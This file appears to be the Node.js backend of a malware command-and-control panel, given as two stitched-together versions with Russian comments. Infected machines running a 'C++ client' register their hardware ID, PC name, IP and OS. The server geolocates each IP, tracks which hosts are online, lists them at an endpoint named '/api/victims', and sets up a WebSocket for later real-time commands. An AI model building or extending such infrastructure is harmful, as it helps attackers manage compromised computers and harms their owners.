const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

app.use(express.static(__dirname));
app.use(express.json());

let clients = [];

// --- GeoIP через бесплатный ipwho.is ---
async function lookupCountry(ip) {
    if (!ip || ip === '0.0.0.0' || ip.startsWith('127.') || ip.startsWith('192.168.') || ip.startsWith('10.')) {
        return { country: 'Local', code: '' };
    }
    try {
        const r = await fetch(`https://ipwho.is/${encodeURIComponent(ip)}`);
        if (!r.ok) return { country: 'N/A', code: '' };
        const j = await r.json();
        if (j.success === false) return { country: 'N/A', code: '' };
        return { country: j.country || 'N/A', code: (j.country_code || '').toLowerCase() };
    } catch (e) {
        return { country: 'N/A', code: '' };
    }
}

// --- Регистрация/пинг от C++ клиента ---
app.post('/api/register', async (req, res) => {
    const body = req.body || {};
    const uid = body.uid || body.hwid;
    const pcName = body.pcName;
    const ip = body.ip;
    const os = body.os;

    if (!uid) return res.status(400).json({ error: 'hwid required' });

    let existing = clients.find(c => c.hwid === uid);
    if (existing) {
        existing.pcName = pcName || existing.pcName;
        existing.ip = ip || existing.ip;
        existing.os = os || existing.os;
        existing.lastSeen = Date.now();
        existing.status = 'online';
        // обновим страну, если ещё не определена
        if (!existing.country || existing.country === 'N/A' || existing.country === 'Local') {
            const geo = await lookupCountry(existing.ip);
            existing.country = geo.country;
            existing.countryCode = geo.code;
        }
    } else {
        const geo = await lookupCountry(ip);
        clients.push({
            hwid: uid,
            pcName: pcName || 'Unknown',
            ip: ip || '0.0.0.0',
            os: os || 'N/A',
            country: geo.country,
            countryCode: geo.code,
            status: 'online',
            lastSeen: Date.now()
        });
    }
    res.json({ ok: true });
});

// --- Список для сайта ---
app.get('/api/victims', (req, res) => {
    res.json(clients.map(c => ({
        hwid: c.hwid,
        pcName: c.pcName,
        ip: c.ip,
        os: c.os,
        country: c.country,
        countryCode: c.countryCode,
        status: c.status || 'online'
    })));
});

// --- Авто-оффлайн ---
setInterval(() => {
    const now = Date.now();
    clients.forEach(c => {
        if (now - (c.lastSeen || 0) > 60000) c.status = 'offline';
    });
}, 10000);

// --- WebSocket (на будущее) ---
wss.on('connection', (ws) => {
    ws.on('message', (message) => {
        try {
            const data = JSON.parse(message);
            if (data.type === 'register') {
                const uid = data.uid || data.hwid;
                const existing = clients.find(c => c.hwid === uid);
                if (existing) {
                    existing.socket = ws;
                    existing.status = 'online';
                    existing.lastSeen = Date.now();
                } else {
                    clients.push({
                        hwid: uid,
                        pcName: data.pcName || 'Unknown',
                        ip: data.ip || '0.0.0.0',
                        os: data.os || 'N/A',
                        country: 'N/A',
                        countryCode: '',
                        status: 'online',
                        lastSeen: Date.now(),
                        socket: ws
                    });
                }
            }
        } catch (e) { console.error('WS parse error:', e); }
    });
    ws.on('close', () => { clients = clients.filter(c => c.socket !== ws); });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Сервер запущен на порту ${PORT}`));const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

app.use(express.static(__dirname));
app.use(express.json());

// Хранилище клиентов (в памяти)
let clients = [];

// --- HTTP API: регистрация/пинг от C++ клиента ---
app.post('/api/register', (req, res) => {
    const { uid, pcName, ip, os } = req.body || {};
    if (!uid) return res.status(400).json({ error: 'uid required' });

    const existing = clients.find(c => c.uid === uid);
    if (existing) {
        existing.pcName = pcName || existing.pcName;
        existing.ip = ip || existing.ip;
        existing.os = os || existing.os;
        existing.lastSeen = Date.now();
        existing.status = 'online';
    } else {
        clients.push({
            uid,
            pcName: pcName || 'Unknown',
            ip: ip || '0.0.0.0',
            os: os || 'N/A',
            status: 'online',
            lastSeen: Date.now()
        });
    }
    res.json({ ok: true });
});

// --- HTTP API: список клиентов для сайта ---
app.get('/api/victims', (req, res) => {
    res.json(clients.map(c => ({
        uid: c.uid,
        pcName: c.pcName,
        ip: c.ip,
        os: c.os,
        status: c.status || 'online'
    })));
});

// Каждые 10 сек: кто не пинговал > 60 сек — оффлайн
setInterval(() => {
    const now = Date.now();
    clients.forEach(c => {
        if (now - (c.lastSeen || 0) > 60000) c.status = 'offline';
    });
}, 10000);

// --- WebSocket (на будущее, для команд в реальном времени) ---
wss.on('connection', (ws) => {
    console.log('WebSocket клиент подключен');

    ws.on('message', (message) => {
        try {
            const data = JSON.parse(message);
            if (data.type === 'register') {
                const existing = clients.find(c => c.uid === data.uid);
                if (existing) {
                    existing.socket = ws;
                    existing.status = 'online';
                    existing.lastSeen = Date.now();
                } else {
                    clients.push({
                        uid: data.uid,
                        pcName: data.pcName || 'Unknown',
                        ip: data.ip || '0.0.0.0',
                        os: data.os || 'N/A',
                        status: 'online',
                        lastSeen: Date.now(),
                        socket: ws
                    });
                }
            }
        } catch (e) {
            console.error('WS parse error:', e);
        }
    });

    ws.on('close', () => {
        clients = clients.filter(c => c.socket !== ws);
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Сервер запущен на порту ${PORT}`);
});
